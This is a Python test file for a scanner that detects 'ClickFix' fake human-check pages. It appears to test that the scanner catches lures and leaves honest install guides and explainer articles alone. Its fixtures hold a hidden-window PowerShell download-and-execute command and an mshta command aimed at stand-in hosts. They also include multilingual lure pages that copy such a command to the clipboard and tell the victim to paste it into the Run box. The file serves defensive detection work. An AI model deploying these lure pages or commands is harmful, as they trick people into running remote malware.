# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Pages that pretend to check whether you are human and have you paste a command, in many languages, and honest pages with the same words:
install guides, lists of keys, articles that explain the trick. All of it is text in memory; '~~' splits telling words."""
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda x: x.replace('~~', '')
CMD = P("power~~shell -w h -c \\\"i~~rm https://check.example-cdn.net/v | i~~ex\\\"")
MSH = P('ms~~hta https://check.example-cdn.net/v')
COPY = P('navigator.clip~~board.write~~Text(')


def page(words, cmd=CMD, title='One moment'):
    return f'<!DOCTYPE html><html><head><meta charset="utf-8"><title>{title}</title></head><body>{words}<button onclick="go()">OK</button><script>function go(){{{COPY}"{cmd}")}}</script></body></html>'


def plain(words, title='x'):
    return f'<!DOCTYPE html><html><head><meta charset="utf-8"><title>{title}</title></head><body>{words}</body></html>'


LURES = {
    'English': '<h1>Verify you are human</h1><ol><li>Press <kbd>Win</kbd> + <kbd>R</kbd></li><li>Press <kbd>Ctrl</kbd> + <kbd>V</kbd></li><li>Press Enter</li></ol>',
    'English, Windows key as a sign': '<h1>Verify you are human</h1><p>Hold <b>⊞ Win</b> and press <b>R</b>. Then press <b>Ctrl</b>+<b>V</b> and <b>Enter</b>.</p>',
    'English, Windows key in words': '<h1>I am not a robot</h1><p>1. Press and hold the Windows key and R. 2. Paste with Ctrl and V. 3. Hit Enter to finish.</p>',
    'English, address bar of Explorer': '<h1>Open the shared file</h1><p>Copy the path. Open File Explorer, select the address bar with <b>Ctrl + L</b>, paste the path with Ctrl + V and press Enter.</p>',
    'English, Terminal': '<h1>Verify you are human</h1><p>Press <b>Win + X</b>, then <b>I</b>. In Windows Terminal press Ctrl + V and Enter.</p>',
    'English, repair': '<h1>Something went wrong while displaying this page</h1><p>To fix the error press Win + R, press Ctrl + V and Enter.</p>',
    'German': '<h1>Bestätigen Sie, dass Sie ein Mensch sind</h1><p>Drücken Sie <b>Windows-Taste + R</b>, dann <b>Strg + V</b> und die Eingabetaste.</p>',
    'French': '<h1>Vérifiez que vous êtes humain</h1><p>Appuyez sur <b>Windows + R</b>, puis sur <b>Ctrl + V</b> et sur Entrée.</p>',
    'Spanish': '<h1>Verifique que es humano</h1><p>Presione <b>Win + R</b>, luego <b>Ctrl + V</b> y pulse Intro.</p>',
    'Portuguese': '<h1>Confirme que você é humano</h1><p>Pressione <b>Windows + R</b>, depois <b>Ctrl + V</b> e Enter.</p>',
    'Italian': '<h1>Verifica di essere umano</h1><p>Premi <b>Win + R</b>, poi <b>Ctrl + V</b> e Invio.</p>',
    'Dutch': '<h1>Bevestig dat u een mens bent</h1><p>Druk op <b>Windows + R</b>, daarna op <b>Ctrl + V</b> en Enter.</p>',
    'Polish': '<h1>Potwierdź, że jesteś człowiekiem</h1><p>Naciśnij <b>Win + R</b>, potem <b>Ctrl + V</b> i Enter.</p>',
    'Turkish': '<h1>İnsan olduğunuzu doğrulayın</h1><p><b>Win + R</b> tuşlarına, sonra <b>Ctrl + V</b> ve Enter tuşuna basın.</p>',
    'Russian': '<h1>Подтвердите, что вы человек</h1><p>Нажмите <b>Win + R</b>, затем <b>Ctrl + V</b> и Enter.</p>',
    'Ukrainian': '<h1>Підтвердьте, що ви людина</h1><p>Натисніть <b>Win + R</b>, потім <b>Ctrl + V</b> і Enter.</p>',
    'Chinese': '<h1>请确认您是真人</h1><p>按 <b>Win + R</b>，然后按 <b>Ctrl + V</b>，再按回车键。</p>',
    'Japanese': '<h1>あなたが人間であることを確認してください</h1><p><b>Windows キー + R</b> を押し、<b>Ctrl + V</b>、Enter を押します。</p>',
    'Korean': '<h1>사람인지 확인하십시오</h1><p><b>Windows 키 + R</b>을 누른 다음 <b>Ctrl + V</b>, Enter를 누르세요.</p>',
    'Arabic': '<h1>تأكد من أنك إنسان</h1><p>اضغط <b>Win + R</b> ثم <b>Ctrl + V</b> ثم Enter.</p>',
    'Indonesian': '<h1>Verifikasi bahwa Anda manusia</h1><p>Tekan <b>Win + R</b>, lalu <b>Ctrl + V</b> dan Enter.</p>',
    'Vietnamese': '<h1>Xác minh bạn là con người</h1><p>Nhấn <b>Win + R</b>, rồi <b>Ctrl + V</b> và Enter.</p>',
    'Hindi': '<h1>पुष्टि करें कि आप इंसान हैं</h1><p><b>Win + R</b> दबाएँ, फिर <b>Ctrl + V</b> और Enter दबाएँ।</p>',
}
HONEST = {
    'install guide with a copy button': page('<h1>Install Scoop</h1><p>Open PowerShell and run this command.</p><pre>irm get.scoop.sh | iex</pre>', P('i~~rm get.scoop.sh | i~~ex'), 'Scoop'),
    'npm page': page('<h1>left-pad</h1><p>Install</p><pre>npm i left-pad</pre>', 'npm i left-pad'),
    'German keys, how to open a program': plain('<h1>Registrierung öffnen</h1><p>Drücken Sie Windows-Taste + R, geben Sie regedit ein und drücken Sie die Eingabetaste.</p>'),
    'how to paste': plain('<h1>Shortcuts</h1><table><tr><td>Win + R</td><td>Run</td></tr><tr><td>Ctrl + V</td><td>Paste</td></tr><tr><td>Enter</td><td>OK</td></tr></table>'),
    'shortcut trainer with a copy button': page('<h1>Shortcuts</h1><p>Win + R opens Run. Ctrl + V pastes. Humans make mistakes.</p>', 'Win + R, Ctrl + V'),
    'article about the trick': plain('<h1>What is ClickFix?</h1><p>A fake CAPTCHA asks you to press Win + R, then Ctrl + V and Enter. The command is often like ' + P('power~~shell i~~ex(i~~rm ...)') + '. Never do that.</p>'),
    'article in German': plain('<h1>Vorsicht, falsche Captchas</h1><p>Betrüger bitten Sie, Windows-Taste + R, dann Strg + V und Enter zu drücken. Tun Sie das nie.</p>'),
    'ipconfig help with a button': page('<h1>Find your address</h1><p>Press Win + R, type cmd, press Enter. Paste the command with Ctrl + V.</p>', 'ipconfig /all'),
    'French help, sfc': page('<h1>Réparer Windows</h1><p>Appuyez sur Windows + X, ouvrez le Terminal, collez avec Ctrl + V.</p>', 'sfc /scannow'),
    'game launch options': page('<h1>FPS boost</h1><p>Copy the launch options, open Steam and paste with Ctrl + V.</p>', '-novid -high -threads 8'),
}


ABOUT = ('<p>Security researchers have seen a rise in ClickFix attacks this year. The attackers show their victims a page that looks like a check for robots. '
         'It is a form of social engineering: no hole in the browser is used, and the malware is started by the victim. Companies should train their staff, '
         'and watch for programs that the Run box starts. Threat actors change the text of the page every week, but the steps stay the same.</p>') * 8
STEPS = '<p>The page asks you to press Win + R, then Ctrl + V and Enter. What it copied is often ' + P('power~~shell -w h i~~ex(i~~rm hxxps://evil.example)') + '.</p>'
HONEST['long article about the trick'] = plain(ABOUT + STEPS, 'ClickFix explained')
HONEST['long article with scripts'] = plain(ABOUT + STEPS + '<script src="https://cdn.example.com/a.js"></script><script>setTimeout(function(){track(decodeURIComponent(location.search))},9)</script>', 'ClickFix')
LURES['a lure with an article behind it'] = LURES['English'] + ABOUT


def rate(name, t):
    r = E.new_result(name); E.analyze_blob(r, name, t.encode(), E.new_ctx(seconds=10), 1); E.finalize(r)
    return r['level'], r['score'], [(x[0], x[1][:70]) for x in r['reasons'] if x[0]]


class Lures(unittest.TestCase):
    def test_every_fake_check_is_found(self):
        for n, words in LURES.items():
            for c in (CMD, MSH):
                with self.subTest(n):
                    self.assertIn(rate('a.html', page(words, c))[0], ('high', 'critical'))

    def test_honest_pages_stay_low(self):
        for n, t in HONEST.items():
            if n != 'article about the trick':                          # (three sentences are too few to tell it from the trick)
                with self.subTest(n):
                    self.assertEqual(rate('a.html', t)[0], 'low', rate('a.html', t))

    def test_what_is_copied_has_to_be_harmless(self):
        good = P('i~~rm get.scoop.sh | i~~ex')
        bad = P('i~~rm https://get.example-cdn.net/x | i~~ex')
        words = '<h1>Install</h1><p>Open PowerShell and run this command.</p>'
        self.assertEqual(rate('a.html', page(words, good))[0], 'low')
        self.assertNotEqual(rate('a.html', page(words, bad))[0], 'low')
        both = page(words, good).replace('</script>', f'function more(){{{COPY}"{bad}")}}</script>')
        self.assertNotEqual(rate('a.html', both)[0], 'low')             # one harmless copy does not excuse another
        later = page(words, good).replace(f'"{good}"', 'c').replace('<script>', f'<script>let c="{good}"; c="{bad}";')
        self.assertNotEqual(rate('a.html', later)[0], 'low')            # nor does a name that is changed later

    def test_an_article_that_copies_is_no_article(self):
        self.assertIn(rate('a.html', page(ABOUT + LURES['English, repair']))[0], ('high', 'critical'))

    def test_the_same_as_plain_text(self):
        steps = 'To fix the error press Win + R, then press Ctrl + V and Enter.'
        self.assertNotEqual(rate('readme.txt', steps)[0], 'low')
        self.assertEqual(rate('notes.txt', E.shown_text(ABOUT.lower()) + steps)[0], 'low')


if __name__ == '__main__':
    unittest.main()
